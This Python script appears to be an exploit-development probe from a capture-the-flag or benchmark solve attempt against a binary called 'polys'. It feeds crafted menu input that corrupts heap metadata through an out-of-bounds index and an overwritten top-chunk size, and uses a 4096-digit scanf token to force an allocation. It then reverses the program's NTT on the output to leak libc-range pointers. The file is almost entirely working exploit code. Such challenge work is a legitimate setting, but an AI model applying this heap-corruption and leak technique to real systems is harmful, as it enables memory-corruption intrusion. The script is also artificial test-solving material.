#!/usr/bin/env python3
import re
import subprocess
from pathlib import Path

MOD = 0x88000001
N = 128
ROOT = 3
OLD_TOP = 0x1F6C1
TARGET = 0x6C1
TOP_MUL = (TARGET * pow(OLD_TOP, -1, MOD)) % MOD
HERE = Path("/work/solve/attempt-codex-01")
BIN = HERE / "extracted/polys"


def ntt(a, invert=False):
    a = list(a) + [0] * (N - len(a))
    j = 0
    for i in range(1, N):
        bit = N >> 1
        while j & bit:
            j ^= bit
            bit >>= 1
        j ^= bit
        if i < j:
            a[i], a[j] = a[j], a[i]

    length = 2
    while length <= N:
        wlen = pow(ROOT, (MOD - 1) // length, MOD)
        if invert:
            wlen = pow(wlen, MOD - 2, MOD)
        for i in range(0, N, length):
            w = 1
            half = length // 2
            for j in range(half):
                u = a[i + j]
                v = (a[i + j + half] * w) % MOD
                a[i + j] = (u + v) % MOD
                a[i + j + half] = (u - v) % MOD
                w = (w * wlen) % MOD
        length <<= 1

    if invert:
        inv_n = pow(N, MOD - 2, MOD)
        a = [(x * inv_n) % MOD for x in a]
    return a


def add_poly(lines, idx, deg, coeff):
    lines.extend(["1", str(idx), str(deg)])
    for i in range(deg + 1):
        lines.append(str(coeff if i == 0 else 0))


def mul(lines, a, b):
    lines.extend(["2", str(a), str(b)])


def show(lines, idx_token):
    lines.extend(["4", idx_token])


def build_input():
    lines = []

    # idx0 length 0xf0. idx2 length 0x11 grows it by repeated multiplication.
    add_poly(lines, 0, 15, 1)
    add_poly(lines, 2, 16, 1)
    for _ in range(14):
        mul(lines, 2, 0)

    # Degree-0 keeps len[253] byte == 0xf0 after the top-size write.
    add_poly(lines, 1, 0, TOP_MUL)

    # idx3 is the later copy destination; the rest position slot 253's chunk.
    for idx in range(3, 10):
        add_poly(lines, idx, 0, 1)

    mul(lines, 0, 253)    # ptr253 low byte -> 0xf0, source window starts at ...b7f0.
    mul(lines, 1, 253)    # corrupt page-ending top size at ...b940.

    # Giant leading-zero token triggers scanf's malloc(2048), parses as index 0.
    # scanf consumes the first non-digit separator; place the next raw-read menu
    # command immediately after that separator so the mixed stdio/read stream
    # resumes at a digit.
    show(lines, ("0" * 4096) + "A2")

    # Copy 512 bytes from ptr253 (...b7f0, which now spans old-top fd/bk) to idx3.
    lines.extend(["253", "3"])
    show(lines, "3")
    lines.append("5")
    return "\n".join(lines) + "\n"


def parse_sections(stdout):
    sections = []
    marker = re.compile(r"Polynomial at index (\d+) coefficients")
    lines = stdout.splitlines()
    i = 0
    while i < len(lines):
        m = marker.search(lines[i])
        if not m:
            i += 1
            continue
        nums = []
        i += 1
        while i < len(lines) and not marker.search(lines[i]):
            nums.extend(int(x) for x in re.findall(r"\b\d+\b", lines[i]))
            i += 1
        sections.append((int(m.group(1)), nums))
    return sections


def qword_candidates(lo_mod, hi):
    out = []
    for k in range(3):
        lo = lo_mod + k * MOD
        if lo <= 0xFFFFFFFF:
            out.append((hi << 32) | lo)
    return out


def main():
    data = build_input()
    (HERE / "leak_probe.in").write_text(data)
    proc = subprocess.run([str(BIN)], input=data.encode(), stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=5)
    stdout = proc.stdout.decode("latin-1", errors="replace")
    stderr = proc.stderr.decode("latin-1", errors="replace")
    (HERE / "leak_probe.stdout").write_text(stdout)
    (HERE / "leak_probe.stderr").write_text(stderr)

    print(f"returncode={proc.returncode} top_multiplier={TOP_MUL:#x}")
    print(f"stdout_sections={[(idx, len(nums)) for idx, nums in parse_sections(stdout)]}")
    if stderr:
        print("stderr:")
        print(stderr[-1000:])

    sections = parse_sections(stdout)
    if not sections:
        return
    idx, coeffs = sections[-1]
    raw = ntt(coeffs[:N], invert=False)
    (HERE / "leak_probe.raw").write_text("\n".join(f"{i:03d}: {x:08x}" for i, x in enumerate(raw)) + "\n")

    leaks = []
    for i in range(0, len(raw) - 1, 2):
        for q in qword_candidates(raw[i], raw[i + 1]):
            if (q >> 40) in (0x7F, 0x7E):
                leaks.append((i, q))
    print(f"last_section_index={idx} raw_leak_candidates={[(i, hex(q)) for i, q in leaks[:16]]}")


if __name__ == "__main__":
    main()
